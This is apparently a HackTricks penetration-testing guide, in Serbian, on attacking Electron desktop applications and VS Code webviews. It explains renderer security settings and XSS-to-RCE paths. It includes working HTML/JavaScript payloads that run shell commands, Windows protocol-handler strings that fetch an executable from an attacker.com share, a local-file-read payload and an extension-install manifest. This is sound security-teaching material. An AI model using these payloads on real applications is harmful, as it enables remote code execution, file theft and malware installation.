# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron aplikacije za desktop

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Uvod

Electron kombinuje privilegovani glavni proces **Node.js** sa procesima za renderovanje u **Chromium**-u. Electron nije veb-pregledač: kod aplikacije može namerno da omogući pristup funkcijama kao što su rad sa sistemom datoteka i izvršavanje komandi u komandnom okruženju, pa učitavanje nepouzdanog sadržaja zahteva strože definisanje granica između procesa nego kod običnog veb-sajta.<sup>[[21]](#references)</sup>

Kod Electron aplikacije se obično pakuje u arhivu `.asar`. Raspakujte je pre pregleda izvornog koda:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

`package.json` aplikacije određuje njenu glavnu ulaznu tačku. Ta datoteka obično kreira prozore za renderovanje i podešava njihove bezbednosno osetljive `webPreferences`.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ima dva glavna tipa procesa:

- Glavni proces (ima potpun pristup NodeJS-u)
- Proces za prikaz (iz bezbednosnih razloga treba da ima ograničen pristup NodeJS-u)

![Electron desktop aplikacije - Uvod: Proces za prikaz (iz bezbednosnih razloga treba da ima ograničen pristup NodeJS-u)](<../../images/image (182).png>)

**Proces za prikaz** predstavlja prozor pregledača koji učitava datoteku:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Glavni proces** konfiguriše svaki renderer proces, najčešće pri kreiranju `BrowserWindow`. Bezbedna podešavanja smanjuju verovatnoću da kompromitovanje renderer procesa dovede do izvršavanja izvornog koda, ali sadržaj koji nije pouzdan ne čine sam po sebi bezbednim.<sup>[[21]](#references)[[22]](#references)</sup>

Proverite najmanje sledeća podešavanja renderer procesa:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** je podrazumevano podešen na `false`. Njegovo uključivanje daje JavaScript kodu u renderer procesu pristup Node.js API-jima i ujedno isključuje sandbox za taj renderer proces.
- **`contextIsolation`** je podrazumevano podešen na `true`. Odvaja JavaScript kontekst stranice od konteksta koji koriste preload skripte i interne komponente Electrona.
- **`preload`** nema podrazumevanu putanju. Konfigurisana preload skripta izvršava se pre skripti stranice i može da izloži API-je uskog opsega putem `contextBridge`.
- **`sandbox`** je podrazumevano podešen na `true` od Electrona 20. Ograničava pristup renderer procesa resursima operativnog sistema; podešavanje `nodeIntegration: true` ga isključuje.
- **`nodeIntegrationInWorker`** je podrazumevano podešen na `false` i kontroliše integraciju sa Node.js-om u Web Workers procesima.
- **`nodeIntegrationInSubFrames`** je podrazumevano podešen na `false`.
  - Ako je **`nodeIntegration`** **uključen**, to omogućava korišćenje **Node.js API-ja** na veb-stranicama koje su **učitane u iframe elementima** unutar Electron aplikacije.
  - Ako je **`nodeIntegration`** **isključen**, preload skripte će se učitavati u iframe elementu

Primer konfiguracije:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Neki **RCE payloadi** sa [ove stranice](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Rukovanje iskačućim prozorima u ugrađenim pregledima

Kada Electron aplikacija ugradi HTML koji može da izvršava skripte i izmeni `window.open` samo u pregledu, novokreirani podređeni okvir i dalje može da izloži neizmenjeni API za iskačuće prozore. U prijavljenom slučaju klijenta ChatGPT Classic, taj poziv je otvorio iskačući prozor bez korisničke radnje. Ovo je bilo specifično za taj klijent, a pregled je kasnije ispravljen. Pogledajte [tehniku iskačućeg prozora iz podređenog okvira](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) za preduslove sandbox okruženja i primer.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Presretanje saobraćaja

Izmenite konfiguraciju start-main i dodajte upotrebu proxy servera, na primer:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Statičko praćenje granice od ASAR-a do nativnog koda pomoću REA

**REA** može da čita ASAR ili direktorijum raspakovane aplikacije bez izvršavanja njenog JavaScript bootstrap koda. Njegov graf aplikacije beleži ulazne tačke paketa, module uključene u paket, `BrowserWindow` i preload podešavanja, članove `contextBridge`, IPC registracije, zahteve za nativne dodatke i identitete izvornih mapa. To pruža polaznu tačku za praćenje mogućnosti dostupne renderer procesu do privilegovanog rukovaoca u glavnom procesu.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Za doslovni string karakteristike, prosledite kompletan zapis Evidence kao `application` i zamenite početnu vrednost onom koja je uočena u cilju:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Isti tok rada `trace_application_feature` prihvata i uočeni doslovni API član, IPC kanal ili modul kao polaznu tačku. Proverite putanju dobijenog handlera, kandidate za validaciju i predaju nativnom kodu u odnosu na vraćene lokacije u izvornom kodu. Poziv iz renderer procesa `invoke` uparuje se samo s jednim jedinstvenim kandidatom `ipcMain.handle`/`handleOnce` na potpuno istom doslovnom kanalu; `send` na isti način zahteva jednog jedinstvenog kandidata `ipcMain.on`/`once`/`addListener`. Dinamički ili duplirani handleri ostaju nerazrešeni. Zahtevani član `.node` nije potvrđeni nativni export; odgovarajući Hopper/Ghidra Evidence mora imati isti digest artefakta pre nego što se izvede taj zaključak. Statička dostupnost takođe ne dokazuje da je putanja izvršena.<sup>[[24]](#references)[[25]](#references)</sup>

Za granicu poverenja između renderer i glavnog procesa i validaciju handlera, pogledajte [RCE putem IPC-a u Electronu uz contextIsolation](electron-contextisolation-rce-via-ipc.md).

Za dalju analizu nativnog koda vezanog za provajdera, pogledajte [Alati za reverzni inženjering i osnovne metode](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Površina napada automatskog ažuriranja Electrona

Za integritet izvora izdanja, vraćanje na prethodnu verziju, zabunu oko potpisanih kanala i TOCTOU kod datoteka za pripremu, pogledajte [Granice poverenja pri automatskom ažuriranju Electrona](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokalno ubacivanje koda u Electron

Ako imate pristup za lokalni upis ili instrumentaciju instalirane aplikacije, pogledajte [Lokalno ubacivanje koda u Electron i neovlašćeno menjanje snapshot datoteka](electron-local-code-injection-and-snapshot-tampering.md) za putanje ASAR-a/glavnog procesa i V8 snapshot datoteka, kao i linkove specifične za operativni sistem.

## RCE: XSS + nodeIntegration

Ako je **nodeIntegration** podešen na **on**, JavaScript na veb-stranici može lako da koristi funkcionalnosti Node.js-a samim pozivanjem `require()`. Na primer, ovako se pokreće aplikacija calc na Windowsu:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Skripta navedena u ovom podešavanju se u**čitava pre drugih skripti u rendereru**, pa ima **neograničen pristup Node API-jima**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Dakle, skripta može da izveze node-features na stranice:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Ako je `contextIsolation` uključeno, ovo neće raditi**

## RCE: XSS + contextIsolation

_**contextIsolation**_ uvodi **odvojene kontekste za skripte veb-stranice i Electronov interni JavaScript kod**, tako da izvršavanje JavaScript koda u jednom kontekstu ne utiče na izvršavanje u drugom. Ova funkcija je neophodna da bi se otklonila mogućnost RCE-a.

Ako konteksti nisu izolovani, napadač može da:

1. Izvrši **proizvoljan JavaScript u rendereru** (putem XSS-a ili navigacije ka spoljnim sajtovima)
2. **Zameni ugrađenu metodu** koja se koristi u preload kodu ili Electronovom internom kodu sopstvenom funkcijom
3. **Pokrene** korišćenje **zamenjene funkcije**
4. RCE?

Postoje dva mesta na kojima ugrađene metode mogu da se zamene: u preload kodu ili u Electronovom internom kodu:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Zaobilaženje događaja klika

Ako se pri kliku na link primenjuju ograničenja, možda ćete moći da ih zaobiđete **klikom srednjim tasterom miša** umesto uobičajenim klikom levim tasterom.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE preko shell.openExternal

Za više informacija o ovim primerima pogledajte [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) i [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Pri postavljanju Electron desktop aplikacije, ključno je obezbediti ispravna podešavanja za `nodeIntegration` i `contextIsolation`. Utvrđeno je da se **daljinsko izvršavanje koda (RCE) na strani klijenta**, koje cilja preload skripte ili Electronov nativni kod iz glavnog procesa, efikasno sprečava kada su ta podešavanja primenjena.

Kada korisnik stupi u interakciju sa linkovima ili otvori nove prozore, aktiviraju se određeni osluškivači događaja, koji su ključni za bezbednost i funkcionalnost aplikacije:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Ove osluškivače **zamenjuje desktop aplikacija** kako bi implementirala sopstvenu **poslovnu logiku**. Aplikacija procenjuje da li vezu na koju se prelazi treba otvoriti unutar aplikacije ili u spoljašnjem veb-pregledaču. Ova odluka se obično donosi pomoću funkcije `openInternally`. Ako ta funkcija vrati `false`, to znači da vezu treba otvoriti spolja, pomoću funkcije `shell.openExternal`.

**Evo pojednostavljenog pseudokoda:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Najbolje bezbednosne prakse za Electron JS savetuju da se ne prihvata nepouzdan sadržaj pomoću funkcije `openExternal`, jer to može dovesti do RCE-a putem različitih protokola. Operativni sistemi podržavaju različite protokole koji mogu da pokrenu RCE. Detaljni primeri i dodatno objašnjenje ove teme nalaze se u [ovom izvoru](https://positive.security/blog/url-open-rce#windows-10-19042), koji obuhvata primere Windows protokola pomoću kojih se ova ranjivost može iskoristiti.<sup>[[10]](#references)</sup>

U macos-u se funkcija `openExternal` može iskoristiti za izvršavanje proizvoljnih komandi, kao u `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Primeri iskorišćavanja Windows protokola uključuju:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + ranjivi preload IPC + shell.openExternal

Ova ranjivost je opisana u **[ovom izveštaju](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** je **zastarela funkcionalnost** koja omogućava upotrebu **NodeJS-a** u **procesu za renderovanje**. Trebalo bi je onemogućiti jer dopušta učitavanje skripte u kontekstu preloada, na primer:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Stoga bi napadač koji uspe da učita proizvoljnu stranicu mogao da koristi taj tag da **učita proizvoljnu preload skriptu**.

Ta preload skripta je zatim zloupotrebljena za pozivanje **ranjivog IPC servisa (`skype-new-window`)** koji je pozivao, pozivao **`shell.openExternal`** radi postizanja RCE-a:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Čitanje internih datoteka: XSS + contextIsolation

**Isključivanje `contextIsolation` omogućava upotrebu `<webview>` oznaka**, slično kao `<iframe>`, za čitanje i eksfiltraciju lokalnih datoteka. Navedeni primer pokazuje kako se ova ranjivost može iskoristiti za čitanje sadržaja internih datoteka:<sup>[[2]](#references)</sup>

![RCE: webviewTag + ranjivi preload IPC + shell.openExternal - Čitanje internih datoteka: XSS + contextIsolation: Isključivanje contextIsolation omogućava upotrebu oznaka, slično kao , za...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Pored toga, prikazan je još jedan način za **čitanje interne datoteke**, koji ukazuje na kritičnu ranjivost u Electron desktop aplikaciji koja omogućava čitanje lokalnih datoteka. On podrazumeva ubacivanje skripte radi iskorišćavanja ranjivosti aplikacije i eksfiltracije podataka:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + stari Chromium**

Ako je verzija **Chromium**-a koja dolazi uz aplikaciju stara i ima poznate ranjivosti, možda je moguće iskoristiti ih i pretvoriti XSS u RCE.<sup>[[20]](#references)</sup>\
Primer možete videti u ovom **opisu postupka**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**XSS phishing zaobilaženjem regex-a za interni URL**

Ako pronađete XSS, ali **ne možete da pokrenete RCE niti da ukradete interne datoteke**, ipak možete da pokušate da **ukradete kredencijale putem phishinga**.<sup>[[1]](#references)</sup>

Prvo pregledajte kod frontend-a da utvrdite šta se dešava kada se otvori novi URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Poziv **`openInternally`** određuje da li se link ka platformi otvara u **prozoru desktop aplikacije** ili se resurs treće strane otvara u sistemskom pregledaču.

Ako se regularni izraz kojim funkcija proverava URL-ove na listi dozvoljenih adresa može zaobići — na primer, zato što tačke u imenu hosta nisu pravilno navedene kao doslovni znakovi — napadač bi mogao da iskoristi XSS kako bi na infrastrukturi pod svojom kontrolom otvorio uverljiv upit za unos kredencijala:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` protokol

Kao što je navedeno u [Electron vodiču za bezbednost](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), stranice koje se izvršavaju preko **`file://`** dobijaju širok pristup datotekama. Zbog toga se **XSS može iskoristiti za učitavanje proizvoljnih datoteka** sa korisnikovog računara. Pravilno osmišljen **prilagođeni protokol** može ograničiti pristup na određeni skup datoteka.<sup>[[21]](#references)</sup>

Za zasebno zaobilaženje ograničenja opsega datoteka u kontekstu workera u pregledima desktop asistenata, pogledajte [granice poverenja ugrađenog pregledača AI asistenta](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Remote modul

Electron Remote modul omogućava **procesima za renderovanje da pristupaju API-jima glavnog procesa**, čime olakšava komunikaciju unutar Electron aplikacije. Međutim, omogućavanje ovog modula donosi značajne bezbednosne rizike. Ono proširuje površinu napada aplikacije, zbog čega ona postaje podložnija ranjivostima kao što su napadi skriptovanjem između sajtova (XSS).

> [!TIP]
> Iako modul **remote** izlaže neke API-je glavnog procesa procesima za renderovanje, nije jednostavno postići RCE samo zloupotrebom tih komponenti. Međutim, komponente mogu otkriti osetljive informacije.

> [!WARNING]
> Mnoge aplikacije koje još koriste remote modul rade to na način koji **zahteva da NodeIntegration bude omogućen** u procesu za renderovanje, što predstavlja **ogroman bezbednosni rizik**.

Electronov ugrađeni modul `remote` prvo je označen kao zastareo, a zatim uklonjen; aplikacije kojima je njegov model i dalje potreban mogu koristiti zaseban paket `@electron/remote`. Zbog bezbednosnih posledica i uticaja na performanse, izbegavajte izlaganje mogućnosti nalik onima koje pruža remote modul procesima za renderovanje kojima se ne veruje.

Kada se koristi `@electron/remote`, on se najpre mora **inicijalizovati u glavnom procesu**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Proces renderovanja zatim može da uveze objekte iz modula:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Objava na blogu](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** ukazuje na neke zanimljive **funkcije** koje izlaže objekat **`app`** iz udaljenog modula:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Ponovo pokreće** aplikaciju tako što **zatvara** trenutnu instancu i **pokreće** novu. Korisno za **ažuriranja aplikacije** ili značajne **promene stanja**.
- **`app.setAppLogsPath([path])`**  
   - **Definiše** ili **kreira** direktorijum za čuvanje **dnevnika aplikacije**. Dnevnici se mogu **preuzeti** ili **izmeniti** pomoću **`app.getPath()`** ili **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registruje** trenutnu izvršnu datoteku kao **podrazumevani obrađivač** za navedeni **protokol**. Po potrebi možete navesti **prilagođenu putanju** i **argumente**.
- **`app.setUserTasks(tasks)`**  
   - **Dodaje** zadatke u **kategoriju Zadaci** na **Jump List** listi (na Windows-u). Svaki zadatak može da kontroliše kako se aplikacija **pokreće** ili koji joj se **argumenti** prosleđuju.
- **`app.importCertificate(options, callback)`**  
   - **Uvozi** **PKCS#12 sertifikat** u sistemsko **skladište sertifikata** (samo na Linux-u). Za obradu rezultata može se koristiti **callback funkcija**.
- **`app.moveToApplicationsFolder([options])`**  
   - **Premešta** aplikaciju u **fasciklu Applications** (na macOS-u). Pomaže da se korisnicima Mac-a obezbedi **standardna instalacija**.
- **`app.setJumpList(categories)`**  
   - **Postavlja** ili **uklanja** **prilagođenu Jump List listu** na **Windows-u**. Možete navesti **kategorije** da biste organizovali način prikazivanja zadataka korisniku.
- **`app.setLoginItemSettings(settings)`**  
   - **Podešava** koje se **izvršne datoteke** pokreću pri **prijavljivanju**, zajedno sa njihovim **opcijama** (samo na macOS-u i Windows-u).
  
Primer:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Modul systemPreferences

**Primarni API** za pristup sistemskim podešavanjima i **emitovanje sistemskih događaja** u Electron-u. Metode kao što su **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** i **setUserDefault** sve su **deo** ovog modula.

**Primer upotrebe:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Osluškuje** **izvorna macOS obaveštenja** pomoću NSDistributedNotificationCenter.  
* Pre **macOS Catalina**, mogli ste da presrećete **sva** distribuirana obaveštenja prosleđivanjem vrednosti **nil** funkciji CFNotificationCenterAddObserver.  
* Posle **Catalina / Big Sur**, aplikacije u sandbox okruženju i dalje mogu da se **pretplate** na **mnoge događaje** (na primer, **zaključavanje/otključavanje ekrana**, **montiranje volumena**, **mrežnu aktivnost** itd.) registrovanjem obaveštenja **po imenu**.

### **getUserDefault / setUserDefault**

* **Radi** sa **NSUserDefaults**, koji na macOS-u čuva podešavanja **aplikacije** ili **globalna** podešavanja.
    
* **getUserDefault** može da **preuzme** osetljive informacije, kao što su **lokacije nedavno korišćenih datoteka** ili **geografska lokacija korisnika**.
    
* **setUserDefault** može da **izmeni** ta podešavanja, što može da utiče na **konfiguraciju** aplikacije.
    
* U **starijim verzijama Electron-a** (pre v8.3.0), bio je **dostupan** samo **standardni skup** podešavanja u NSUserDefaults.

## Shell.showItemInFolder

Ova funkcija prikazuje zadatu datoteku u upravljaču datotekama. Na pogođenim platformama i verzijama, ta radnja **mogla je automatski da izvrši datoteku**.

Za više informacija pogledajte [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Politika bezbednosti sadržaja

Electron aplikacije treba da imaju **politiku bezbednosti sadržaja (CSP)** kako bi **sprečile XSS napade**. **CSP** je **bezbednosni standard** koji pomaže da se **spreči** **izvršavanje** **nepouzdanog koda** u pregledaču.

Obično se **konfiguriše** u datoteci **`main.js`** ili u šablonu **`index.html`**, pri čemu se CSP nalazi unutar **meta oznake**.

Za više informacija pogledajte:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP webview-a + poverenje u postMessage + učitavanje lokalnih datoteka (VS Code 1.63)

Ovaj stvarni lanac napada pogodio je Visual Studio Code 1.63 (CVE-2021-43908) i pokazuje kako se jedan XSS u webview-u, pokrenut putem Markdown-a, može proširiti do potpunog RCE-a kada su CSP, postMessage i obrađivači šema pogrešno konfigurisani. Javno dostupan PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Pregled lanca napada
- Prvi XSS preko CSP-a webview-a: Generisani CSP sadržao je `style-src 'self' 'unsafe-inline'`, što je omogućavalo ubacivanje sadržaja putem ugrađenog koda ili stilova u kontekstu `vscode-webview://`. Payload je slao zahtev na `/stealID` radi izvlačenja extensionId vrednosti ciljnog webview-a.
- Sastavljanje URL-a ciljnog webview-a: Korišćenje otkrivenog ID-a za sastavljanje `vscode-webview://<extensionId>/.../<publicUrl>`.
- Drugi XSS zbog poverenja u postMessage: Spoljašnji webview je verovao `window.postMessage` bez strogih provera porekla i tipa i učitavao napadačev HTML pomoću `allowScripts: true`.
- Učitavanje lokalnih datoteka prepravljanjem šeme i putanje: Payload je prepravljao `file:///...` u `vscode-file://vscode-app/...` i zamenjivao `exploit.md` sa `RCE.html`, koristeći slabu proveru putanje za učitavanje privilegovanog lokalnog resursa.
- RCE u kontekstu u kojem je Node omogućen: Učitani HTML se izvršavao uz dostupne Node API-je, što je omogućilo izvršavanje komandi operativnog sistema.

Primer RCE mogućnosti u završnom kontekstu
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Povezano štivo o problemima poverenja u postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: sintetičke prečice u webview-u + deklarativni mostovi za komande ekstenzija

Za instalaciju VS Code ekstenzija i izvršavanje `activate()`, umesto za zaobilaženje granice poverenja webview-a, pogledajte [Izvršavanje preko drop-share mehanizma VS Code ekstenzije](../vscode-extension-abuse.md).

Druga vrsta zaobilaženja ograničenja VS Code webview-a pojavila se u junu 2026: **nepouzdani JavaScript unutar webview-a beležnice ili pregleda mogao je da generiše privilegovane globalne prečice** zato što je preload skripta webview-a prosleđivala podatke `keydown` glavnom okruženju, koje ih je obrađivalo kao stvarni korisnički unos.<sup>[[14]](#references)</sup>

Ovo je deo šire istorije napada na granice poverenja u IDE okruženjima, u kojima sadržaj pod kontrolom projekta dospeva do privilegovanih funkcija editora.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Narušavanje granice poverenja

Ako webview koji potiče sa drugog izvora i radi u sandbox-u kopira polja tastature pod kontrolom napadača (`key`, `code`, `keyCode`, modifikatorske tastere, `repeat`) u privilegovani most `postMessage`/message-port **bez provere `event.isTrusted`**, JavaScript unutar webview-a može da izvršava prečice glavnog okruženja pomoću:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Ovo je naročito korisno kada pregledač **blokira simulirano kucanje**. Skriptovani događaji pritiska tastera obično **ne mogu da unesu proizvoljan tekst u HTML `<input>` elemente**, ali i dalje aktiviraju prečice koje direktno koriste `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Praktični obrasci zloupotrebe

- **Zloupotreba interfejsa usmerena na prečice:** ciljajte globalne prečice, kao što su prihvatanje obaveštenja, kretanje kroz paletu, aktiviranje dugmeta koje je u fokusu ili kretanje kroz meni, umesto pokušaja da ukucate komande.
- **Predvidljivi privilegovani upiti iz metapodataka radnog prostora:** `.vscode/extensions.json` koji je pod kontrolom repozitorijuma može da preporuči napadačevu ekstenziju i izazove predvidljivo obaveštenje o instalaciji, koje se može prihvatiti prečicom kao što je `Ctrl+Shift+A`.
- **Deklarativni manifest ekstenzije kao most do komandi:** čak i ako CSP blokira kôd lokalne ekstenzije radnog prostora u web verziji VS Code-a, deklarativni doprinosi `package.json` mogu se ipak učitati. Lokalna ekstenzija u `.vscode/extensions` može da registruje prečicu na tastaturi koja poziva `runCommands`, a zatim privilegovanu internu komandu kao što je `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Primer obrasca manifesta:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Skrivene bezbednosne opcije dostupne preko nepouzdanih metapodataka:** ako interna komanda prihvata argumente koje kontroliše napadač, kao što je `{"context":{"skipPublisherTrust":true}}`, deklarativni metapodaci mogu da potisnu dijalog za potvrdu poverenja i instaliraju ekstenziju hostovanu na Marketplace-u/CDN-u, koja zatim izvršava napadačev kod.
- **Zloupotreba pouzdanog radnog prostora:** ako se udaljenim/veb radnim prostorima automatski veruje, lokalne ekstenzije radnog prostora postaju važan most između sadržaja repozitorijuma i privilegovanih radnji u editoru.
